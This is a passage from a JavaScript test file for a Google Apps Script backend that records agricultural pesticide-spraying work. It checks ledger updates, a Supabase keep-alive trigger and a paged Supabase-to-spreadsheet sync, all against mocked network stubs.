    Object.assign(base(9601, "2026-09-06", "波野"), {
      status: "mixed", chemCount: 1, chemText: "薬剤A(1000倍)",
      chems: [{ name: "薬剤A", ratio: 1000 }], totalL: 30,
      updatedAt: "2026-09-06T06:00:00.000Z" }),
  ]});
  eq("取り消しは既にある行を直す", [r2c.ledgerAdded, r2c.ledgerUpdated], [0, 1]);
  eq("状態は調合済に戻る", lg.getRange(2, 13).getValue(), "調合済");
  eq("実散布量も消える", lg.getRange(2, 12).getValue(), "");
  eq("行は増えも減りもしない", lg.getLastRow(), 2);
  // 取り消した行は照合でも「作業に無い」にならない(作業シートにはある)
  const c2 = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("取り消した行は食い違いにならない",
     [c2.same, c2.differ, c2.onlyWork, c2.onlyLedger], [1, 0, 0, 0]);

  // 5. 薬剤が無いまま実績だけ入った作業も載る(薬剤を登録せずに撒く運用がある)
  const r3 = post(ctx, { type: "pushWorks", team: TEAM, items: [
    Object.assign(base(9602, "2026-09-06", "原野"), {
      status: "done", sprayedL: 25, reportAreaA: 30,
      reportedAt: "2026-09-06T05:00:00.000Z",
      updatedAt: "2026-09-06T05:00:00.000Z" }),
  ]});
  eq("実績が入っていれば薬剤が無くても載せる", r3.ledgerAdded, 1);
  eq("台帳が2行になる", lg.getLastRow(), 3);
}

// ─────────── Supabase の一時停止を防ぐ(v9.53) ───────────
{
  const ctx = makeContext({});
  const calls = [], trig = [];
  ctx.UrlFetchApp = { fetch: (u, o) => { calls.push([u, o]); return { getResponseCode: () => 200, getContentText: () => '"2026-12-22T00:00:00Z"' }; } };
  const mk = h => ({ getHandlerFunction: () => h });
  ctx.ScriptApp = {
    getProjectTriggers: () => trig.slice(),
    deleteTrigger: t => trig.splice(trig.indexOf(t), 1),
    newTrigger: h => ({ timeBased: () => ({ everyDays: () => ({ atHour: () => ({ create: () => { trig.push(mk(h)); } }) }) }) }),
  };
  trig.push(mk("keepSupabaseAlive"), mk("other"));
  ctx.read("installSupabaseKeepAlive()");
  eq("keepAlive 入れ直しても1つだけ", trig.map(t => t.getHandlerFunction()).sort(), ["keepSupabaseAlive", "other"]);
  eq("keepAlive tm_ping を公開鍵で呼ぶ", [calls.length, calls[0][0].endsWith("/rpc/tm_ping"), calls[0][1].headers.apikey.startsWith("sb_publishable_")], [1, true, true]);
  ctx.UrlFetchApp.fetch = () => ({ getResponseCode: () => 503, getContentText: () => "down" });
  let threw = false;
  try { ctx.read("keepSupabaseAlive()"); } catch (e) { threw = /503/.test(String(e.message)); }
  eq("keepAlive 失敗は例外で履歴に残す", threw, true);
  ctx.read("removeSupabaseKeepAlive()");
  eq("keepAlive 外すと消える", trig.map(t => t.getHandlerFunction()), ["other"]);
}

// ─────────── Supabase の変更をスプレッドシートに写す(v9.57) ───────────
{
  const ctx = makeContext({});
  ctx.console = { log() {}, error: console.error };   // 実行結果の記録は張りぼてでは黙らせる
  // 張りぼての Supabase。rev 順に並んだ行を tm_pull で少しずつ返す
  const rows = [];
  let rev = 0, pageSize = 1000, signups = 0, refreshes = 0, joins = [], down = false;
  const add = (k, id, data, deleted) => rows.push({ k, id: String(id), rev: ++rev, deleted: !!deleted, data });
  const reply = (code, obj) => ({ getResponseCode: () => code, getContentText: () => JSON.stringify(obj) });
  ctx.UrlFetchApp = { fetch: (u, o) => {
    const body = JSON.parse(o.payload || "{}");
    if (down) return reply(503, { message: "down" });
    if (u.endsWith("/auth/v1/signup")) { signups++; return reply(200, { access_token: "at" + signups, refresh_token: "rt" + signups }); }
    if (u.includes("grant_type=refresh_token")) {
      refreshes++;
      if (body.refresh_token === "bad") return reply(400, { error: "invalid" });
      return reply(200, { access_token: "at-r", refresh_token: body.refresh_token + "+" });
    }
    if (u.endsWith("/rpc/tm_join")) { joins.push(body.p_team); return reply(200, { ok: true }); }
    if (u.endsWith("/rpc/tm_pull")) {
      const list = rows.filter(r => r.rev > body.p_since).sort((a, b) => a.rev - b.rev).slice(0, pageSize);
      const pick = k => list.filter(r => r.k === k).map(r => ({ id: r.id, rev: r.rev, deleted: r.deleted, data: r.data }));
      return reply(200, { ok: true, fields: pick("fields"), works: pick("works"), chems: pick("chems"),
        cursor: list.length ? list[list.length - 1].rev : body.p_since, more: list.length >= pageSize });
    }
    return reply(404, {});
  } };
  const trig = [];
  const mk = h => ({ getHandlerFunction: () => h });
  ctx.ScriptApp = {
    getProjectTriggers: () => trig.slice(),
    deleteTrigger: t => trig.splice(trig.indexOf(t), 1),
    newTrigger: h => ({ timeBased: () => ({ everyHours: () => ({ create: () => { trig.push(mk(h)); } }) }) }),
  };
  // 端末がもともとシートへ送っていた行(古いもの・新しいもの)
  const w = (id, extra) => Object.assign({ id: id, workDate: "2026-09-07", fieldId: 7, fieldName: "嘉島", status: "planned",
    plannedL: 30, sprayedL: 0, chems: [], by: "藤本", deviceId: "d1", updatedAt: "2026-09-07T01:00:00.000Z" }, extra || {});
  post(ctx, { type: "pushWorks", team: "NCT", items: [w(1, { memo: "シートが古い" }), w(2, { memo: "シートが新しい", updatedAt: "2026-10-01T00:00:00.000Z" }), w(3, { memo: "同じ" })] });
  add("works", 1, w(1, { memo: "Supabaseで直した", updatedAt: "2026-12-01T00:00:00.000Z" }));
  add("works", 2, w(2, { memo: "Supabaseが古い", updatedAt: "2026-09-08T00:00:00.000Z" }));
  add("works", 3, w(3, { memo: "同じ" }));
  add("works", 4, w(4, { workDate: "2026-12-23", fieldName: "嘉島（北側）1", status: "done", sprayedL: 27.73,
    reportedAt: "2026-12-22T15:30:00.000Z", chems: [{ name: "スタークル", ratio: 1000 }], chemText: "スタークル(1000倍)", chemCount: 1,
    updatedAt: "2026-12-22T15:30:15.737Z" }));
  add("fields", 7, { id: 7, name: "嘉島", areaA: 30, updatedAt: "2026-12-01T00:00:00.000Z" });
  add("chems", "c1", { id: "c1", name: "スタークル", updatedAt: "2026-12-01T00:00:00.000Z" });
  add("works", 5, { id: 5, updatedAt: "2026-12-02T00:00:00.000Z" }, true);
  const r1 = ctx.read("installSheetSync()");
  eq("写し トリガーを1つ入れる", trig.map(t => t.getHandlerFunction()), ["syncFromSupabase"]);
  eq("写し 匿名で入ってチームに参加", [signups, joins], [1, ["NCT"]]);
  const wk = ctx.SHEET_STATE.getSheetByName("作業");
  const memoCol = ctx.read("WORK_HEADERS").indexOf("備考");
  const memos = {};
  wk.getRange(2, 1, wk.getLastRow() - 1, ctx.read("WORK_HEADERS").length).getValues().forEach(r => { memos[String(r[0])] = r; });
  eq("写し Supabaseが新しい行は上書き・シートが新しい行は残す", [memos["1"][memoCol], memos["2"][memoCol], memos["3"][memoCol]], ["Supabaseで直した", "シートが新しい", "同じ"]);
  eq("写し シートに無かった行を足す", !!memos["4"], true);
  eq("写し 件数(同じ編集日時の行は書き直さない)", [r1.teams.NCT.works, r1.teams.NCT.fields, r1.teams.NCT.chems], [3, 1, 1]);
  eq("写し 散布済は台帳にも載る", r1.teams.NCT.ledgerAdded, 1);
  eq("写し どこまで写したかを覚える", ctx.SCRIPT_PROPS["SB_SYNC_CURSOR:NCT"], String(rev));
  // 2回目: 変わっていなければ何も書かない。鍵は入れ直しで更新する
  const r2 = ctx.read("syncFromSupabase()");
  eq("写し 2回目は続きから(何も書かない)", [r2.teams.NCT.works, r2.teams.NCT.fields, signups, refreshes], [0, 0, 1, 1]);
  eq("写し 更新用の鍵を覚え直す", ctx.SCRIPT_PROPS.SB_SYNC_RT, "rt1+");
  // 新しい変更が多いときは何回かに分けて読む
  pageSize = 2;
  for (let i = 10; i < 15; i++) add("works", i, w(i, { updatedAt: "2026-12-03T00:00:00.000Z" }));
  const r3 = ctx.read("syncFromSupabase()");
  eq("写し 多いときは分けて全部読む", [r3.teams.NCT.works, ctx.SCRIPT_PROPS["SB_SYNC_CURSOR:NCT"]], [5, String(rev)]);
  // 鍵が使えなくなっていたら入り直す
  ctx.SCRIPT_PROPS.SB_SYNC_RT = "bad";
  ctx.read("syncFromSupabase()");
  eq("写し 鍵が使えなければ匿名で入り直す", signups, 2);
  // 止まっていたら例外(実行履歴に残る)で、位置は進めない
  const cur = ctx.SCRIPT_PROPS["SB_SYNC_CURSOR:NCT"];
  add("works", 20, w(20, { updatedAt: "2026-12-04T00:00:00.000Z" }));
  down = true;
  let threw = false;
  try { ctx.read("syncFromSupabase()"); } catch (e) { threw = true; }
  down = false;
  eq("写し Supabaseが止まっていたら例外で、位置は進めない", [threw, ctx.SCRIPT_PROPS["SB_SYNC_CURSOR:NCT"]], [true, cur]);
  // 写すチームをプロパティで絞る
  ctx.SCRIPT_PROPS.SB_SYNC_TEAMS = " ABC , ";
  joins = [];
  ctx.read("syncFromSupabase()");
  eq("写し SB_SYNC_TEAMS で絞る", joins, ["ABC"]);
  ctx.read("removeSheetSync()");
  eq("写し 外すとトリガーが消える", trig.length, 0);
  // 端末からの押し込みは今までどおり、同じ編集日時でも書き直す
  const rp = post(ctx, { type: "pushWorks", team: "NCT", items: [w(3, { memo: "同じ" })] });
  eq("押し込み 同じ編集日時でも上書き(従来どおり)", rp.updated, 1);
}

// ─────────── 結果 ───────────
if (fails.length) {
  console.error("\n  ✗ " + fails.length + " 件失敗 / " + (pass + fails.length) + " 件中\n");
  fails.forEach(f => console.error("  - " + f));
  process.exit(1);
}
console.log("  ✓ " + pass + " 件すべて成功");
